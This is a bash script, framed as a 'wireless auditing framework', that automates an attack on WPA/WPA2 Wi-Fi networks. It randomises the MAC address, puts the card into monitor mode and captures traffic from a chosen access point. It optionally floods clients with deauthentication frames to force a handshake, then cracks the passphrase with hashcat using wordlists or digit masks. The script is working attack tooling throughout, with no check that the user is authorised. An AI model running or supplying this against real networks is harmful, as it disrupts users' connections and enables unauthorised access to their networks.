#!/bin/bash

# =================================================================
# Project     : WLAN Matrix Auditor (Automated Wireless Security Suite)
# Author      : Gautam Suthar
# Description : Automated network auditing framework for testing
#               WPA/WPA2 infrastructure resilience.
# =================================================================

# Ensure the script is executed with administrative privileges
if [[ $EUID -ne 0 ]]; then
   echo "[-] Access Denied: This framework requires administrative (root) privileges."
   exit 1
fi

clear
echo "=========================================================================="
echo "  [::]                     WLAN MATRIX AUDITOR                        [::]"
echo "=========================================================================="
echo "  [+] Developer     : gautam suthar"
echo "  [+] Framework     : Wireless Infrastructure & Protocol Analysis"
echo "  [+] Architecture  : Kali Linux Security Core [GPU Enabled]"
echo "=========================================================================="
echo ""

# =========================================================================
# PHASE 1: DEPENDENCY VERIFICATION & AUTOMATED DEPLOYMENT
# =========================================================================
echo "[*] Launching system pre-flight diagnostics..."
echo "[*] Verifying environment binary compliance..."
echo "--------------------------------------------------------------------------"

# Define critical system binaries required for execution
REQUIRED_PKGS=("hcxtools" "crunch" "macchanger" "aircrack-ng" "seclists" "bzip2")
MISSING_PKGS=()

# Evaluate system path for package availability
for pkg in "${REQUIRED_PKGS[@]}"; do
    if [ "$pkg" == "seclists" ]; then
        if [ ! -d "/usr/share/seclists" ] && [ ! -d "/usr/share/wordlists/seclists" ]; then
            MISSING_PKGS+=("seclists")
        fi
    else
        if ! command -v $pkg &> /dev/null && ! dpkg -s $pkg &> /dev/null; then
            MISSING_PKGS+=("$pkg")
        fi
    fi
done

# Execute automated package synchronization if missing dependencies are found
if [ ${#MISSING_PKGS[@]} -ne 0 ]; then
    echo "[!] Warning: Missing critical dependencies detected: ${MISSING_PKGS[*]}"
    echo "[*] Initializing mirror synchronization and package deployment..."
    sudo apt update -y && sudo apt install -y "${MISSING_PKGS[@]}"
    echo "[+] System state updated: Dependencies installed successfully."
else
    echo "[+] Diagnostics Pass: All required binaries are natively present."
fi

# Map dictionary attack vectors and check filesystem structures
seclist_path="/usr/share/seclists/Passwords/Common-Credentials/top-20000-passwords.txt"
fallback_path="/usr/share/wordlists/seclists/Passwords/Common-Credentials/top-20000-passwords.txt"
rockyou_path="/usr/share/wordlists/rockyou.txt"

# Resolve secondary paths for standard SecLists directory structures
if [ -f "$fallback_path" ]; then seclist_path="$fallback_path"; fi

# Verify wordlist integrity or fall back to high-entropy datasets
if [ ! -f "$seclist_path" ]; then
    seclist_path=$(find /usr/share/seclists/ /usr/share/wordlists/seclists/ -name "top-20000-passwords.txt" -print -quit 2>/dev/null)
    
    if [ -z "$seclist_path" ] || [ ! -f "$seclist_path" ]; then
        echo "[!] SecLists database partition missing. Validating standard wordlist clusters..."
        
        # Decompress core standard wordlist archive if present in target directory
        if [ ! -f "$rockyou_path" ] && [ -f "${rockyou_path}.gz" ]; then
            echo "[*] System Alert: Found compressed core archive (rockyou.txt.gz)."
            echo "[*] Spawning background extraction engine..."
            sudo gunzip -f "${rockyou_path}.gz"
        fi
        
        if [ -f "$rockyou_path" ]; then
            seclist_path="$rockyou_path"
            echo "[+] High-density dictionary map established: $seclist_path"
        else
            echo "[-] Error: Standard dictionaries unavailable. Scanning global system storage..."
            seclist_path=$(find /usr/share/wordlists/ -name "*.txt" -not -path "*/seclists/*" -size +1M -print -quit 2>/dev/null)
        fi
    fi
else
    echo "[+] Target Verification: Cryptographic wordlist mapped: $seclist_path"
fi

# Final structural safety guardrail to ensure dictionary availability
if [ -z "$seclist_path" ] || [ ! -f "$seclist_path" ]; then
    echo "[-] Fatal Exception: No operational dictionary dataset resolved for cryptanalysis."
    exit 1
fi

echo "--------------------------------------------------------------------------"
echo "[+] Pre-flight checklist finalized. RF environment ready for initialization."
echo "=========================================================================="
echo ""

# Sequential visual subsystem delay countdown
echo -n "[+] Initializing core wireless subsystem in 3..."
sleep 1
echo -n " 2..."
sleep 1
echo " 1..."
sleep 1
echo ""

# Determine the native X11/Wayland display terminal architecture
if command -v xfce4-terminal &> /dev/null; then
    terminal_cmd="xfce4-terminal -- bash -c"
elif command -v gnome-terminal &> /dev/null; then
    terminal_cmd="gnome-terminal -- bash -c"
elif command -v qterminal &> /dev/null; then
    terminal_cmd="qterminal -e bash -c"
elif command -v mate-terminal &> /dev/null; then
    terminal_cmd="mate-terminal -- bash -c"
elif command -v xterm &> /dev/null; then
    terminal_cmd="xterm -e bash -c"
else
    echo "[-] Operational Error: No compatible terminal emulator resolved in environment."
    exit 1
fi

# Interrogate wireless bus interfaces via hardware abstractions
echo "[+] Polling local host network interface cards..."
available_interfaces=$(iwconfig 2>/dev/null | grep -o '^[a-zA-Z0-9]*')
echo "$available_interfaces"
echo ""

# Interface selection enforcement loop
while true; do
    read -p "Select operational interface (e.g., wlan0): " iface
    if [ -z "$iface" ]; then
        echo "[-] Error: Interface target assignment cannot be null."
    elif echo "$available_interfaces" | grep -q -w "$iface"; then
        echo "[+] Target hardware interface '$iface' successfully verified."
        break
    else
        echo "[-] Error: Selected interface '$iface' is offline or non-existent."
    fi
done

# Dynamically map standard environment user contexts
if [ -n "$SUDO_USER" ]; then
    real_user="$SUDO_USER"
else
    real_user="kali"
fi

# Initialize persistent session directories with explicit permission control
output_dir="/home/$real_user/aircrack_sessions"
mkdir -p "$output_dir"
chown -R $real_user:$real_user "$output_dir" 2>/dev/null

# Resource cleanup routine for safe termination and system rollback
cleanup() {
    echo ""
    echo "===================================================="
    echo "[+] Graceful termination signal caught. Releasing locked assets..."
    
    if [ -n "$mon_iface" ] && iwconfig 2>/dev/null | grep -q "$mon_iface"; then
        echo "[+] Disengaging RF Monitor Mode layer from $mon_iface..."
        sudo airmon-ng stop "$mon_iface" > /dev/null 2>&1
    fi
    
    echo "[+] Restoring baseline NetworkManager system architectures..."
    sudo ip link set "$iface" up 2>/dev/null
    sudo systemctl start NetworkManager > /dev/null 2>&1
    
    chown -R $real_user:$real_user "$output_dir" 2>/dev/null
    
    echo "[+] System successfully restored to default managed network mode."
    echo "===================================================="
    exit 0
}

# Bind operational interruption hooks to execution cleanup cycle
trap cleanup SIGINT SIGTERM

# Flush interfering kernel processes and scramble physical MAC layers
echo ""
echo "[+] Flushing network protocol locks and generating randomized MAC signature..."
sudo airmon-ng check kill > /dev/null 2>&1
sudo ip link set "$iface" down
sudo macchanger -r "$iface"
sudo ip link set "$iface" up

# Convert target physical interface to active radio frequency monitor mode
echo "[+] Enabling raw physical layer 802.11 monitor interface..."
sudo airmon-ng start "$iface" > /dev/null 2>&1

if iwconfig 2>/dev/null | grep -q "${iface}mon"; then
    mon_iface="${iface}mon"
else
    mon_iface="$iface"
fi

# Spawn asynchronous wide-spectrum reconnaissance listener
echo ""
echo "[+] Spawning global wireless survey monitor in isolated terminal window..."
$terminal_cmd "echo '======================================================='; echo '  [!] WIDE-SPECTRUM WLAN RECONNAISSANCE MATRIX ACTIVE'; echo '  [!] ACTION: PRESS \"q\" TO SUSPEND LIVE TELEMETRY'; echo '======================================================='; echo ''; sudo airodump-ng $mon_iface; exec bash" 2>/dev/null &

sleep 1

# Input ingestion module for explicitly targeted network infrastructure
echo ""
echo "=========================== MATRIX TARGET PROFILE ==========================="

while true; do
    read -p "TARGET MAC ADDRESS (BSSID): " bssid
    if [[ $bssid =~ ^([a-fA-F0-9]{2}:){5}[a-fA-F0-9]{2}$ ]]; then
        break
    else
        echo "[-] Structural Error: Invalid BSSID schema. Input format must match XX:XX:XX:XX:XX:XX"
    fi
done

while true; do
    read -p "OPERATIONAL TRANSMIT CHANNEL: " channel
    if [[ $channel =~ ^[0-9]+$ ]]; then
        break
    else
        echo "[-] Evaluation Error: Channel parameter must be an integer (e.g., 1-13)."
    fi
done

read -p "SESSION LOG STORAGE IDENTIFIER: " file
if [ -z "$file" ]; then
    file="session_capture"
fi
echo "============================================================================="

# Spawn targeted frame sniffer context to disk
echo ""
echo "[+] Initiating targeted wireless frame synchronization engine..."
$terminal_cmd "echo '--- REAL-TIME FRAME INTELLIGENCE MONITOR ---'; sudo airodump-ng --bssid $bssid -c $channel -w $output_dir/$file $mon_iface; exec bash" 2>/dev/null &

# Disassociation and active management frame injection configuration
echo ""
read -p "[?] Execute active frame injection sequence to accelerate target handshake collection? (y/n): " deauth_choice

if [ "$deauth_choice" == "y" ] || [ "$deauth_choice" == "Y" ]; then
    while true; do
        read -p "TARGET STATION MAC (Leave blank for full Broadcast): " client_mac
        if [ -z "$client_mac" ]; then
            break
        elif [[ $client_mac =~ ^([a-fA-F0-9]{2}:){5}[a-fA-F0-9]{2}$ ]]; then
            break
        else
            echo "[-] Structural Error: Invalid Station Client MAC. Use XX:XX:XX:XX:XX:XX format."
        fi
    done

    while true; do
        read -p "INJECTION FRAME COUNT (Default 5, 0 for loop): " packets
        if [ -z "$packets" ]; then
            packets=5
            break
        elif [[ $packets =~ ^[0-9]+$ ]]; then
            break
        else
            echo "[-] Evaluation Error: Frame quantity metrics must be positive integers."
        fi
    done

    echo ""
    echo "[!] Deploying high-density disassociation management frames..."
    
    if [ -z "$client_mac" ] || [ "$client_mac" == "" ]; then
        $terminal_cmd "echo '--- BROADCAST NODE DISASSOCIATION ACTIVE ---'; sudo aireplay-ng --deauth $packets -a $bssid $mon_iface; echo '[+] Injection stream complete. This runtime terminal can be closed.'; sleep 5" 2>/dev/null &
    else
        $terminal_cmd "echo '--- SPECIFIC STATION DISASSOCIATION ACTIVE ---'; sudo aireplay-ng --deauth $packets -a $bssid -c $client_mac $mon_iface; echo '[+] Injection stream complete. This runtime terminal can be closed.'; sleep 5" 2>/dev/null &
    fi
    echo "[+] Injection transmission pipes established successfully."
else
    echo "[+] Active injection omitted. Utilizing passive frame acquisition pipeline."
fi

echo ""
echo "[+] Maintaining persistent frame collection. Intercepting authentication packets..."
read -p "Once signature vector is cached in memory, press [ENTER] to execute Cryptanalysis..."

# =========================================================================
# PHASE 2: ADVANCED CRYPTANALYSIS ENGINE & GPU SUITE
# =========================================================================
echo ""
echo "===================================================="
echo "       WLAN-MATRIX AUTOMATED CRYPTANALYSIS MATRIX    "
echo "===================================================="

cap_file="$output_dir/${file}-01.cap"
hash_file="$output_dir/${file}.hc22000"

if [ -f "$cap_file" ]; then
    echo "[*] Converting raw PCAP dump structures to unified Hashcat Vector formats (.hc22000)..."
    
    if command -v hcxpcapngtool &> /dev/null; then
        hcxpcapngtool -o "$hash_file" "$cap_file" > /dev/null 2>&1
    fi
    
    if [ ! -f "$hash_file" ] || [ ! -s "$hash_file" ]; then
        echo "[-] Error: Failed to compute valid cryptographic hash syntax from capture logs."
        echo "[!] Integrity Check Failed: Re-evaluate authentication frame capture validity."
        read -p "Press [ENTER] to execute emergency recovery rollback..."
        cleanup
    fi
    
    echo "[+] Cryptographic workspace successfully mapped: $hash_file"
    echo ""

    # Check local Hashcat potfiles to verify if the hash has already been broken
    echo "[*] Scanning local potfile cache matrix for pre-existing signatures..."
    
    if sudo hashcat -m 22000 "$hash_file" --check --force > /dev/null 2>&1; then
        echo "--------------------------------------------------------------------------"
        echo "[+] RECONNAISSANCE ALERT: PASSWORD ALREADY CRACKED & REGISTERED IN POTFILE!"
        echo "--------------------------------------------------------------------------"
        echo "[*] Pulling plaintext credentials from local database..."
        echo ""
        sudo hashcat -m 22000 "$hash_file" --show --force
        echo ""
        echo "--------------------------------------------------------------------------"
        read -p "Press [ENTER] to return to safe environment..."
        cleanup
    fi

    read -p "Initialize GPU hardware acceleration for computational validation? (y/n): " gpu_choice

    if [ "$gpu_choice" == "y" ] || [ "$gpu_choice" == "Y" ]; then
        echo ""
        echo "Select Cryptanalysis Strategy Vector:"
        echo "1) Automated Mask Generation (Fixed Constraints + Sequential Search)"
        echo "2) Mass High-Density Dictionary Array (Configured Wordlist Iteration)"
        
        while true; do
            read -p "Selection Index (1-2): " crack_method
            if [ "$crack_method" = "1" ] || [ "$crack_method" = "2" ]; then
                break
            else
                echo "[-] Validation Error: Option must fall exactly within range boundaries [1-2]."
            fi
        done
        
        case $crack_method in
            1)
                echo ""
                echo "--- KEYSPACE MASK DESIGN SUITE ---"
                while true; do
                    read -p "ENTER TARGET CONSTANT PREFIX (e.g., 99, 98): " start_num
                    if [[ $start_num =~ ^[0-9]+$ ]]; then break; else echo "[-] Input Error: Constant constraint must contain digits only."; fi
                done
                
                while true; do
                    read -p "ENTER MAXIMUM PLAINTEXT PASS BOUNDS (LENGTH): " total_digits
                    if [[ $total_digits =~ ^[0-9]+$ ]] && [ "$total_digits" -gt "${#start_num}" ]; then 
                        break
                    else 
                        echo "[-] Input Error: Absolute length metrics must exceed prefix boundaries (${#start_num})."; 
                    fi
                done
                
                prefix_len=${#start_num}
                needed_digits=$((total_digits - prefix_len))
                
                mask=""
                for ((i=0; i<needed_digits; i++)); do mask="${mask}@"; done
                
                echo "[+] Initializing OpenCL runtimes. Dispatching workloads to GPU..."
                $terminal_cmd "echo '--- HARDWARE PIPELINE ACCELERATION ACTIVE ---'; crunch $total_digits $total_digits 0123456789 -t ${start_num}${mask} | sudo hashcat -m 22000 $hash_file -a 0 --force; exec bash" 2>/dev/null &
                ;;
                
            2)
                echo ""
                echo "--- HIGH-DENSITY DICTIONARY COMPUTE CYCLE ---"
                echo "[+] Active Reference Dataset Locked: $seclist_path"
                echo "[+] Routing high-entropy iterations into OpenCL device array..."
                $terminal_cmd "echo '--- GPU HIGH-DENSITY DICTIONARY MATRIX ACTIVE ---'; sudo hashcat -m 22000 $hash_file -a 0 '$seclist_path' --force; exec bash" 2>/dev/null &
                ;;
        esac
    else
        echo "[+] Cryptanalysis bypassed. Session artifacts safely structured at: $output_dir"
    fi
else
    echo "[-] File Storage Error: Required network capture file trace ($cap_file) missing."
fi

echo ""
read -p "Press [ENTER] to initiate hardware cluster release and restore infrastructure..."
cleanup
